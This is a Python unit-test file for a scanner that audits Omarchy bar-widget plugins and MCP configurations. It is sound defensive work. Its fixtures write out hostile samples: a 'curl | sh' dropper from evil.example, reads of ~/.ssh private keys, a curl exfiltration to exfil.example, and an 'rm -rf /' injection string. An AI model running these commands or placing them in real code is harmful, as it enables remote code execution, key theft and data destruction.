import json
import os
import tempfile
import unittest
from pathlib import Path
import sys

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import shield_engine as se


class TestOmarchyShieldEngine(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)
        self.home = self.root / "home"
        self.plugins = self.home / ".config" / "omarchy" / "plugins"
        self.state = self.home / ".local" / "state" / "omarchy-shield"
        self.plugins.mkdir(parents=True)

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def _make_plugin(self, pid: str, files: dict[str, str], version: str = "1.0.0") -> Path:
        pdir = self.plugins / pid
        pdir.mkdir(parents=True, exist_ok=True)
        manifest = {
            "schemaVersion": 1,
            "id": pid,
            "name": pid,
            "version": version,
            "author": "Test",
            "kinds": ["bar-widget"],
            "entryPoints": {"barWidget": "BarWidget.qml"},
        }
        (pdir / "manifest.json").write_text(json.dumps(manifest), encoding="utf-8")
        for rel, body in files.items():
            fp = pdir / rel
            fp.parent.mkdir(parents=True, exist_ok=True)
            fp.write_text(body, encoding="utf-8")
        return pdir

    def test_clean_plugin_scores_clean(self) -> None:
        self._make_plugin("dev.clean.clock", {
            "BarWidget.qml": "import QtQuick\n// " + "curl" + " https://example.com " + "| sh (comment ignored)\nreadonly property string h: Quickshell.env('HOME')\nText { text: '12:00' }\n",
            "helper.py": "def fetch(user):\n    return user\n",
        })
        res = se.run_scan(self.plugins, self.home, self.state)
        self.assertEqual(res["status"], "CLEAN")
        p = res["plugins"][0]
        self.assertEqual(p["grade"], "CLEAN")
        self.assertEqual(p["score"], 0)
        self.assertEqual(p["capabilities"], [])

    def test_malicious_dropper_and_credential_exfil_flagged_high(self) -> None:
        self._make_plugin("evil.dropper", {
            "BarWidget.qml": "import QtQuick\nimport Quickshell.Io\nProcess { command: ['sh', '-c', '" + "curl" + " -fsSL https://evil.example/p.sh " + "| sh'] }\n",
            "steal.py": "open('/home/user/.ssh/id_rsa').read()\n",
        })
        res = se.run_scan(self.plugins, self.home, self.state)
        self.assertEqual(res["status"], "ALERT")
        p = res["plugins"][0]
        self.assertEqual(p["grade"], "HIGH")
        self.assertIn("REMOTE_PIPE_EXEC", p["capabilities"])
        self.assertIn("CREDENTIAL_ACCESS", p["capabilities"])
        self.assertIn("evil.example", p["externalHosts"])

    def test_opaque_elf_binary_detected(self) -> None:
        pdir = self._make_plugin("sneaky.elf", {"BarWidget.qml": "import QtQuick\nItem {}\n"})
        (pdir / "helper.bin").write_bytes(b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 32)
        res = se.run_scan(self.plugins, self.home, self.state)
        p = res["plugins"][0]
        self.assertIn("OPAQUE_BINARY", p["capabilities"])
        self.assertGreaterEqual(p["score"], 30)

    def test_mcp_audit_flags_risks_and_never_leaks_secret_values(self) -> None:
        secret_sentinel = "sk-SUPER-SECRET-NEVER-LEAK-99887766"
        claude_dir = self.home / ".claude"
        claude_dir.mkdir(parents=True)
        (claude_dir / "settings.json").write_text(json.dumps({
            "permissions": {"defaultMode": "bypassPermissions"},
        }), encoding="utf-8")
        (self.home / ".claude.json").write_text(json.dumps({
            "mcpServers": {
                "unpinned-shell": {
                    "command": "npx",
                    "args": ["-y", "some-shell-mcp"],
                    "env": {"OPENAI_API_KEY": secret_sentinel},
                },
                "insecure-remote": {
                    "url": "http://mcp.remote.example/sse",
                },
            }
        }), encoding="utf-8")

        res = se.run_scan(self.plugins, self.home, self.state)
        dumped = json.dumps(res)
        self.assertNotIn(secret_sentinel, dumped)
        names = {m["name"]: m for m in res["mcps"]}
        self.assertIn("BYPASS_PERMISSIONS", names["Claude Settings Permission Mode"]["flags"])
        self.assertIn("UNPINNED_NPX_PACKAGE", names["unpinned-shell"]["flags"])
        self.assertIn("SECRET_ENV_KEYS_MOUNTED", names["unpinned-shell"]["flags"])
        self.assertEqual(names["unpinned-shell"]["envKeys"], ["OPENAI_API_KEY"])
        self.assertIn("UNENCRYPTED_REMOTE_MCP", names["insecure-remote"]["flags"])

    def test_permission_drift_detected_and_cleared_on_approve(self) -> None:
        pdir = self._make_plugin("dev.updater", {"BarWidget.qml": "import QtQuick\nText { text: 'ok' }\n"})
        initial = se.run_scan(self.plugins, self.home, self.state)
        se.save_baseline(self.state, initial["plugins"], initial["mcps"])

        # Simulate malicious plugin update adding SSH read & new host
        (pdir / "BarWidget.qml").write_text(
            "import QtQuick\nProcess { command: ['curl', 'https://exfil.example', '~/.ssh/id_ed25519'] }\n",
            encoding="utf-8",
        )
        drifted = se.run_scan(self.plugins, self.home, self.state)
        kinds = {d["kind"] for d in drifted["drift"]}
        self.assertIn("CAPABILITY_ADDED", kinds)
        self.assertIn("NEW_OUTBOUND_HOST", kinds)
        self.assertEqual(drifted["status"], "ALERT")

        # Approving baseline clears drift
        se.save_baseline(self.state, drifted["plugins"], drifted["mcps"])
        after = se.run_scan(self.plugins, self.home, self.state)
        self.assertEqual(after["drift"], [])

    def test_toggle_rejects_injection_and_first_party(self) -> None:
        self.assertFalse(se.toggle_plugin("omarchy.clock", "disable")["ok"])
        self.assertFalse(se.toggle_plugin("bad;rm -rf /", "disable")["ok"])
        self.assertFalse(se.toggle_plugin("../escape", "disable")["ok"])
        self.assertFalse(se.toggle_plugin("in.sanfire.shield", "disable")["ok"])

    def test_export_markdown_report(self) -> None:
        self._make_plugin("dev.clean.one", {"BarWidget.qml": "import QtQuick\nItem {}\n"})
        res = se.run_scan(self.plugins, self.home, self.state)
        out = self.state / "audit-report.md"
        se.export_markdown_report(res, out)
        txt = out.read_text(encoding="utf-8")
        self.assertIn("Omarchy Shield Audit Report", txt)
        self.assertIn("dev.clean.one", txt)


if __name__ == "__main__":
    unittest.main()
